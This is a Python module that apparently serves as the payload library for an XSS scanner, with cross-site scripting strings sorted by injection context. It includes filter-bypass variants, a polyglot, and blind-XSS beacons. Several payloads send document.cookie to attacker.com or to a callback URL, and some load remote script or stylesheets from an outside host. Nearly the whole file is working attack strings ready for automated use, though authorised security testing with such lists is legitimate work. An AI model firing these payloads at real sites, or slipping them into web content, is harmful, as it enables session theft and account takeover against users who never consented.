"""
PortSwigger XSS Cheat Sheet payload library integrated into the combined tool.
Payloads are categorized by injection context so the scanner can pick the
right one automatically based on where the input is reflected.
"""

from typing import Dict, List

# ---------------------------------------------------------------------------
# Base test payloads (used to detect reflection)
# ---------------------------------------------------------------------------
REFLECTION_TEST_PAYLOADS: List[str] = [
    '"\'"><svg onload=alert(1)>',
    '\"><svg onload=alert(1)>',
    '"><svg onload=alert(1)>',
    "'><svg onload=alert(1)>",
    'xsser_test_marker_1337',
]

# ---------------------------------------------------------------------------
# Context-specific payloads (PortSwigger XSS Cheat Sheet style)
# ---------------------------------------------------------------------------

HTML_PAYLOADS: List[str] = [
    "<script>alert(1)</script>",
    "<script>alert(document.domain)</script>",
    "<script>fetch('https://attacker.com/?c=' + document.cookie)</script>",
    "<body onload=alert(1)>",
    "<iframe src=javascript:alert(1)>",
    "<details open ontoggle=alert(1)>",
    "<audio src=x onerror=alert(1)>",
    "<video><source onerror=alert(1)>",
]

ATTRIBUTE_PAYLOADS: List[str] = [
    '" onmouseover=alert(1) x="',
    "' onmouseover=alert(1) x='",
    " autofocus onfocus=alert(1) ",
    " onclick=alert(1) ",
    " onload=alert(1) ",
    " onerror=alert(1) ",
    '" autofocus onfocus=alert(1) x="',
]

JAVASCRIPT_PAYLOADS: List[str] = [
    "'-alert(1)-'",
    "'-alert(document.domain)-'",
    "\"-alert(1)-\"",
    "')-alert(1)-('",
    "\");alert(1);//",
    "');alert(1);//",
    "`-alert(1)-`",
    "${alert(1)}",
    "<%= alert(1) %>",
]

CSS_PAYLOADS: List[str] = [
    "<style>@import'https://attacker.com/xss.css';</style>",
    "<link rel=stylesheet href='https://attacker.com/xss.css'>",
    "<style>body{background:url('javascript:alert(1)')}</style>",
    "<style>body{-moz-binding:url('https://attacker.com/xss.xml#xss')}</style>",
]

URL_PAYLOADS: List[str] = [
    "javascript:alert(1)",
    "javascript:alert(document.domain)",
    "data:text/html,<script>alert(1)</script>",
    "vbscript:alert(1)",
    "jav\u0027ascript:alert(1)",
]

SVG_PAYLOADS: List[str] = [
    "<svg onload=alert(1)>",
    "<svg><animate onbegin=alert(1) attributeName=x dur=1s>",
    "<svg><script>alert(1)</script>",
    "<svg><foreignObject><div xmlns='http://www.w3.org/1999/xhtml'>"
    "<img src=x onerror=alert(1)></div></foreignObject></svg>",
]

# XSS polyglot (works in multiple contexts)
POLYGLOSS_PAYLOADS: List[str] = [
    "jaVasCript:/*--></title></style></textarea></script></xmp>"
    "<svg/o​nloa​d=alert(1)//>\">",
]

# WAF / filter bypass payloads
BYPASS_PAYLOADS: List[str] = [
    "<ScrIpt>alert(1)</ScrIpt>",
    "<script>ale\\rt(1)</script>",
    "<script>al\\x65rt(1)</script>",
    "<script>a,l,e,r,t,(,1,)</script>",
    "<script>eval('al'+'ert(1)')</script>",
    "<script>top['ale'+'rt'](1)</script>",
    "<img src=x onerror=ale\\rt(1)>",
    "<svg><script>eval(/**/alert(1))</script>",
    "<%2573cript>alert(1)</%2573cript>",
    "<script src=//attacker.com/xss.js>",
]

# Out-of-band / blind XSS beacon payloads (xsshunter-express style)
OOB_PAYLOADS: List[str] = [
    "<script src='{callback_url}'></script>",
    "<img src=x onerror=\"fetch('{callback_url}?c='+document.cookie)\">",
    "<svg onload=\"fetch('{callback_url}?dom='+document.domain+'&cookie='+document.cookie)\">",
    "<body onload=\"new Image().src='{callback_url}?c='+document.cookie\">",
]

# Stored XSS / persistent test markers
STORED_TEST_MARKERS: List[str] = [
    "XSS_STORED_TEST_{token}",
    "<!--XSS_STORED_TEST_{token}-->",
]

# Mapping of context -> payload list
CONTEXT_PAYLOAD_MAP: Dict[str, List[str]] = {
    "html": HTML_PAYLOADS,
    "attribute": ATTRIBUTE_PAYLOADS,
    "javascript": JAVASCRIPT_PAYLOADS,
    "css": CSS_PAYLOADS,
    "url": URL_PAYLOADS,
    "svg": SVG_PAYLOADS,
    "polyglot": POLYGLOSS_PAYLOADS,
    "bypass": BYPASS_PAYLOADS,
    "oob": OOB_PAYLOADS,
}

ALL_PAYLOADS: List[str] = (
    HTML_PAYLOADS
    + ATTRIBUTE_PAYLOADS
    + JAVASCRIPT_PAYLOADS
    + CSS_PAYLOADS
    + URL_PAYLOADS
    + SVG_PAYLOADS
    + POLYGLOSS_PAYLOADS
    + BYPASS_PAYLOADS
)

__all__ = [
    "REFLECTION_TEST_PAYLOADS",
    "HTML_PAYLOADS",
    "ATTRIBUTE_PAYLOADS",
    "JAVASCRIPT_PAYLOADS",
    "CSS_PAYLOADS",
    "URL_PAYLOADS",
    "SVG_PAYLOADS",
    "POLYGLOSS_PAYLOADS",
    "BYPASS_PAYLOADS",
    "OOB_PAYLOADS",
    "STORED_TEST_MARKERS",
    "CONTEXT_PAYLOAD_MAP",
    "ALL_PAYLOADS",
]
